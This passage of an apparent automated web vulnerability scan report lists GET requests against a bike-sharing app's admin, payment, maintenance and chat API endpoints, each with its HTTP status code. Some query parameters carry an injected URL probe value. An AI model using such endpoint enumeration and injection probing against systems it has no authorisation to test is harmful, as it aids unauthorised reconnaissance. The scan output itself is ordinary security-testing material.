  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/1042901220129269643`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/9043386633301665388
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/9043386633301665388`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inventario
  * Node Name: `http://frontend/api/admin/flota/inventario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inventario/
  * Node Name: `http://frontend/api/admin/flota/inventario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo
  * Node Name: `http://frontend/api/admin/flota/rebalanceo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/2127858020231689516
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/2127858020231689516`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento
  * Node Name: `http://frontend/api/admin/mantenimiento`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/
  * Node Name: `http://frontend/api/admin/mantenimiento/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/8794512501232406753
  * Node Name: `http://frontend/api/admin/mantenimiento/8794512501232406753`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/1274334904150169622
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/1274334904150169622`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/historial
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/historial`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/historial/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/historial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/4525742009727939939
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/4525742009727939939`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes%3Festado=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes (estado)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes%3Festado=ABIERTA
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes (estado)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/9060881274182082381
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/9060881274182082381`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/4272180158436711746
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/4272180158436711746`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/service-vencidos
  * Node Name: `http://frontend/api/admin/mantenimiento/service-vencidos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/service-vencidos/
  * Node Name: `http://frontend/api/admin/mantenimiento/service-vencidos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos
  * Node Name: `http://frontend/api/admin/mensajes-muertos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/
  * Node Name: `http://frontend/api/admin/mensajes-muertos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/6602574464949935126
  * Node Name: `http://frontend/api/admin/mensajes-muertos/6602574464949935126`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos
  * Node Name: `http://frontend/api/admin/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos%3Festado=PENDIENTE&concepto=TIEMPO_EXTRA&q=q&desde=desde&hasta=hasta&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos (concepto,desde,estado,hasta,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/
  * Node Name: `http://frontend/api/admin/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10
  * Node Name: `http://frontend/api/admin/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/
  * Node Name: `http://frontend/api/admin/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/2087254229177639623
  * Node Name: `http://frontend/api/admin/pagos/10/2087254229177639623`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/3135008923924796979
  * Node Name: `http://frontend/api/admin/pagos/3135008923924796979`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/conciliacion%3Fdesde=desde&hasta=hasta
  * Node Name: `http://frontend/api/admin/pagos/conciliacion (desde,hasta)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/conciliacion/
  * Node Name: `http://frontend/api/admin/pagos/conciliacion/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks
  * Node Name: `http://frontend/api/admin/pagos/webhooks`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks%3Fresultado=http%253A%252F%252Fwww.google.com%252F&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos/webhooks (pagina,resultado,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks%3Fresultado=RECIBIDO&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos/webhooks (pagina,resultado,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/
  * Node Name: `http://frontend/api/admin/pagos/webhooks/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/3176118996774162684
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/3176118996774162684`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/3598170073983819259
  * Node Name: `http://frontend/api/admin/pagos/webhooks/3598170073983819259`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/sistema
  * Node Name: `http://frontend/api/admin/sistema`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/sistema/
  * Node Name: `http://frontend/api/admin/sistema/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones
  * Node Name: `http://frontend/api/admin/suscripciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/
  * Node Name: `http://frontend/api/admin/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/7381629333304935473
  * Node Name: `http://frontend/api/admin/suscripciones/7381629333304935473`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/2809881402451929498
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/2809881402451929498`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes
  * Node Name: `http://frontend/api/almacenes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/
  * Node Name: `http://frontend/api/almacenes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10/
  * Node Name: `http://frontend/api/almacenes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes/1478584056797530376
  * Node Name: `http://frontend/api/almacenes/1478584056797530376`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes
  * Node Name: `http://frontend/api/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/
  * Node Name: `http://frontend/api/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10
  * Node Name: `http://frontend/api/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/
  * Node Name: `http://frontend/api/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/8937055408894068224
  * Node Name: `http://frontend/api/anclajes/10/8937055408894068224`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/4144712039010142580
  * Node Name: `http://frontend/api/anclajes/4144712039010142580`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth
  * Node Name: `http://frontend/api/auth`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/
  * Node Name: `http://frontend/api/auth/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/1617052932867636344
  * Node Name: `http://frontend/api/auth/1617052932867636344`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/me/
  * Node Name: `http://frontend/api/auth/me/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/
  * Node Name: `http://frontend/api/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/
  * Node Name: `http://frontend/api/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/6580971937584719751
  * Node Name: `http://frontend/api/bicicletas/10/6580971937584719751`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/7530150904677178653
  * Node Name: `http://frontend/api/bicicletas/7530150904677178653`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat
  * Node Name: `http://frontend/api/chat`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/
  * Node Name: `http://frontend/api/chat/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10
  * Node Name: `http://frontend/api/chat/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/
  * Node Name: `http://frontend/api/chat/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/7558509788976098936
  * Node Name: `http://frontend/api/chat/10/7558509788976098936`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes
  * Node Name: `http://frontend/api/chat/10/mensajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/
  * Node Name: `http://frontend/api/chat/10/mensajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/8045279087856931053
  * Node Name: `http://frontend/api/chat/10/mensajes/8045279087856931053`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/nuevos
  * Node Name: `http://frontend/api/chat/10/mensajes/nuevos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/nuevos/
  * Node Name: `http://frontend/api/chat/10/mensajes/nuevos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/7219835644436681339
  * Node Name: `http://frontend/api/chat/7219835644436681339`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones
  * Node Name: `http://frontend/api/cupones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/
  * Node Name: `http://frontend/api/cupones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/3885345869018997321
  * Node Name: `http://frontend/api/cupones/3885345869018997321`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar%3Fcodigo=codigo&membresiaId=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/cupones/validar (codigo,membresiaId)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar%3Fcodigo=codigo&membresiaId=10
  * Node Name: `http://frontend/api/cupones/validar (codigo,membresiaId)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar/
  * Node Name: `http://frontend/api/cupones/validar/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/docs/
  * Node Name: `http://frontend/api/docs/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/
  * Node Name: `http://frontend/api/estaciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/
  * Node Name: `http://frontend/api/estaciones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/6692527559344829209
  * Node Name: `http://frontend/api/estaciones/10/6692527559344829209`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/anclajes/
  * Node Name: `http://frontend/api/estaciones/10/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/6935474105361967436
  * Node Name: `http://frontend/api/estaciones/6935474105361967436`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/
  * Node Name: `http://frontend/api/membresias/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/
  * Node Name: `http://frontend/api/membresias/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/7383527054445907238
  * Node Name: `http://frontend/api/membresias/10/7383527054445907238`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/historial-precios
  * Node Name: `http://frontend/api/membresias/10/historial-precios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/historial-precios/
  * Node Name: `http://frontend/api/membresias/10/historial-precios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/4627752710033049372
  * Node Name: `http://frontend/api/membresias/4627752710033049372`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones
  * Node Name: `http://frontend/api/migraciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/
  * Node Name: `http://frontend/api/migraciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones/8896044301190116994
  * Node Name: `http://frontend/api/migraciones/8896044301190116994`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones/plantilla
  * Node Name: `http://frontend/api/migraciones/plantilla`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/plantilla/
  * Node Name: `http://frontend/api/migraciones/plantilla/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo
  * Node Name: `http://frontend/api/monitoreo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/
  * Node Name: `http://frontend/api/monitoreo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/2884162085691748758
  * Node Name: `http://frontend/api/monitoreo/2884162085691748758`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/967120153634037245
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/967120153634037245`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/historial
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/historial`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/historial/
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/historial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/
  * Node Name: `http://frontend/api/notificaciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10
  * Node Name: `http://frontend/api/notificaciones/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/
  * Node Name: `http://frontend/api/notificaciones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/6509578708819387110
  * Node Name: `http://frontend/api/notificaciones/10/6509578708819387110`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/740738079790594200
  * Node Name: `http://frontend/api/notificaciones/740738079790594200`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/no-leidas/
  * Node Name: `http://frontend/api/notificaciones/no-leidas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/
  * Node Name: `http://frontend/api/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10
  * Node Name: `http://frontend/api/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/
  * Node Name: `http://frontend/api/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/4437206888019506095
  * Node Name: `http://frontend/api/pagos/10/4437206888019506095`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/8192437530349335799
  * Node Name: `http://frontend/api/pagos/8192437530349335799`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/pasarela/
  * Node Name: `http://frontend/api/pagos/pasarela/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook
  * Node Name: `http://frontend/api/pagos/webhook`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/
  * Node Name: `http://frontend/api/pagos/webhook/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/1079412847406308277
  * Node Name: `http://frontend/api/pagos/webhook/1079412847406308277`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/ping/
  * Node Name: `http://frontend/api/ping/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes
  * Node Name: `http://frontend/api/reportes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/
  * Node Name: `http://frontend/api/reportes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/4796153773344455603
  * Node Name: `http://frontend/api/reportes/4796153773344455603`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area
  * Node Name: `http://frontend/api/reportes/area`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/
  * Node Name: `http://frontend/api/reportes/area/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/3653460689763566228
  * Node Name: `http://frontend/api/reportes/area/3653460689763566228`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv%3Ftabla=tabla&desde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/area/csv (agrupar,comparar,desde,hasta,incluirPrueba,tabla)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv%3Ftabla=tabla&desde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/area/csv (agrupar,comparar,desde,hasta,incluirPrueba,tabla)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv/
  * Node Name: `http://frontend/api/reportes/area/csv/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
